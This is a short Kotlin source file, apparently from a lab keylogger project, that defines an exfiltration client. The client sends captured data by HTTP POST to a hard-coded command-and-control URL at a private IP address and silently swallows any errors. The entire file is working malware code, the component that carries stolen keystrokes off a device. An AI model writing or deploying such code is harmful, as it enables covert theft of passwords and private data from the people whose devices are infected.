package com.lab.keylogger

import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody

object ExfilClient {
    private val client = OkHttpClient()
    private const val C2_URL = "http://192.168.1.3:8080/log"

    fun send(data: String) {
        val body = data.toRequestBody("text/plain".toMediaType())
        val req = Request.Builder().url(C2_URL).post(body).build()
        client.newCall(req).enqueue(object : Callback {
            override fun onFailure(call: Call, e: java.io.IOException) {}
            override fun onResponse(call: Call, response: Response) { response.close() }
        })
    }
}
